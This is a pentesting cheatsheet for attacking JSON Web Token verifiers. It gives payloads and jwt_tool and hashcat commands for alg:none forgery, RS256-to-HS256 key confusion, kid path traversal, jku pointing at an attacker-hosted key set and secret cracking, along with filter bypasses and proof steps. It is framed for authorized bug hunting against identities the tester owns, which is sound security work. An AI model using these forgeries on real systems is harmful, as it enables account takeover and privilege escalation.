<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# JWT crypto payload cheatsheet

## When to use

Use this when auth or session state is a `header.payload.signature` token in a
bearer header, cookie, or response body. Decode the header first. Every mode
below is a verifier bug: it trusts the token's own algorithm, key location, or
key identifier instead of a server-side policy.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Any `alg` | `alg:"none"` with an empty signature | Protected data returned for another identity |
| `RS256` | HS256 signed with the RSA public key | Same, with only the algorithm changed |
| `kid` header | Path traversal to a known file | Accepted with that file as the HMAC key |
| `jku` or `x5u` | A JWKS you host | Verifier fetches your key and accepts |
| `jwk` header | Embedded attacker public key | Signature validates against it |
| HS256 weak secret | Hashcat mode 16500 or jwt_tool crack | Secret recovered, then forge |
| Claims only | Swap `sub`, `role`, `org_id`, `exp` | Foreign object or admin action succeeds |

## Canary

Forge only to a second test identity you own, and put a unique claim value such
as `"note":"bf71337"` in the payload where the app stores it. The proof is data
returned for that identity, not the token bytes. Never forge to a real customer
or a shared admin account you do not control.

## Minimal payloads

```json
{"alg":"none","typ":"JWT"}
{"alg":"HS256","kid":"../../../../../../../dev/null"}
{"sub":"bf71337","role":"admin"}
```

```sh
jwt_tool <token> -X a
jwt_tool <token> -X k -pk public.pem
jwt_tool <token> -X i
jwt_tool <token> -X s -ju https://bf71337.oob.example/jwks.json
hashcat -a 0 -m 16500 jwt.txt rockyou.txt
```

Keep the trailing dot when the signature is empty. For key confusion, sign the
edited payload with HS256 using the PEM public key as the secret. For `kid`,
point at a file whose contents you can predict, such as `/dev/null`.

## Encoding and bypasses

| Blocked | Variant |
|---|---|
| lowercase `none` | `None`, `NONE`, `nOnE` |
| empty signature | strip the segment, keep both dots |
| key confusion rejected | confirm the verifier accepts HS256 at all |
| `kid` traversal | different depths, absolute path, URL in `kid` |
| `jku` allowlist | open redirect or SSRF path on the target's own domain |
| claim names differ | decode a real token and reuse its exact shape |
| expiry checks | remove `exp`, set `nbf` in the past, `exp` far future |
| duplicate keys | same header key twice for parser differentials |

## Confirmation

Show cross-identity data: another user's object, an admin listing, or a completed
admin action using the forged token. Include the control: the original token must
return only your own data, and a token with one signature byte changed must be
rejected. A 200 on your own account page only proves the forge loads, not that
the app trusted it.

## False positives and traps

1. A 200 on a public or self page is not impact. Check whose data came back.
2. The app may ignore claims and authorize from a server session; the forge has no effect.
3. `alg:none` rejected does not mean safe; try key confusion next.
4. Reflection of a decoded token in debug or UI is not acceptance.
5. An expired real token produces failures that look like verifier bugs.
6. Cracking may recover a decoy or old secret; verify it live.
7. `kid` traversal needs the verifier to read file contents as the key.

## Write-back

```bash
hx coverage set --class jwt --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
